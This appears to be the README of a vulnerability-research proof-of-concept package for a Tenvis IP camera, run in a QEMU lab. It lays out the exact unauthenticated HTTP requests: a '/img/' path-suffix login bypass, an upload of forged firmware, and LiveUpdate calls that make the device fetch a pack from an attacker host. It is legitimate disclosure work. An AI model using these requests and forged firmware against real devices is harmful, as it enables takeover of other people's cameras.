# PoC and verification material — Tenvis JPT3815W (firmware B10-04)

All scripts work on the original sample
(`downloads/batch_10/tenvis/IPC_V2.7.24_HW-V2.4_1129.zip`, SHA-256 `cf050974…e9ae251`) and never modify it.
`_work/` is scratch and is deleted when the report is finished.

| File | Purpose |
|---|---|
| `verify_static.py` | Re-checks the 50 static claims of README.md (addresses, strings, checksum logic) against `bin/goahead` and the official pack; writes the annotated capstone listings used for `image/1.png`, `image/2.png`. Output: `emulation_evidence/glm_run/static/verify_static.txt` |
| `mdis.py` | Annotated capstone listing helper for the MIPS32LE binaries (dynsym, GOT and string references) |
| `forge.py` | Builds `forged_ok.bin` (official pack + attacker string in the uImage name field, recomputed header CRC32 and vendor CRC16) and `forged_bad.bin` (stale CRC16, negative control) |
| `http_poc.py` | The HTTP requests only: web upload / LiveUpdate without credentials, for a target you own |
| `emu/` | Full-system QEMU lab: `run_all.sh` = `extract.sh` → `build.sh` → `poc_launch.py upload|live` |
| `make_shots.py` | Renders `image/*.png` from the listings and the recorded transcripts (`tools/shot/shot.py`) |

## Static re-verification

```sh
bash poc/emu/extract.sh                                   # -> _work/lab/b4/rootfs, _work/lab/b4/IPC_TVS_V2.7.24.bin
python3 -I poc/verify_static.py _work/lab/b4/rootfs _work/lab/b4/IPC_TVS_V2.7.24.bin /tmp/lst
python3 -I poc/forge.py _work/lab/b4/rootfs/bin/goahead _work/lab/b4/IPC_TVS_V2.7.24.bin /tmp/pack
```

## Emulated device (what was run for this report)

```sh
bash poc/emu/run_all.sh upload live        # one VM at a time, ~3 min per mode
python3 poc/make_shots.py <dir with *.lst> emulation_evidence/glm_run image
```

`poc_launch.py` packs the vendor rootfs unmodified as an initramfs, boots it with
`qemu-system-mipsel -M malta -cpu 24Kf` (Debian `vmlinux-4.19.0-21-4kc-malta`), forwards the guest's
web port 81 to a loopback port and sends the PoC requests from the host.  Lab-only additions are an
`LD_PRELOAD` device model (`devices_poc.c`: NVRAM/GPIO/watchdog ioctls, MTD partitions as files,
`reboot()` intercepted) and an observer (`watch.go`).

## Requests sent by the PoC (no `Authorization` header anywhere)

```text
GET  /                                            -> 401   (login enforced)
GET  /upgrade_status.cgi                          -> 401
GET  /upgrade_status.cgi/img/                     -> 200   (whitelist substring "img/" skips the login)
POST /goform/mysys_upgrade_proc   <forged_ok.bin> -> 401
POST /goform/mysys_upgrade_proc/img/ <forged_bad.bin> -> 302, then "Invalid pack file type!" (CRC16 enforced)
POST /goform/mysys_upgrade_proc/img/ <forged_ok.bin>  -> 302, then upg_status=6, Kernel+RootFS written
GET  /upgrade_status.cgi/img/?op=set_upgurl&upgurl=http://<attacker>/forged_ok.bin   -> "ok."
GET  /upgrade_status.cgi/img/?op=live_upg&pk=http://<attacker>/forged_ok.bin          -> 302, pack fetched over HTTP
```
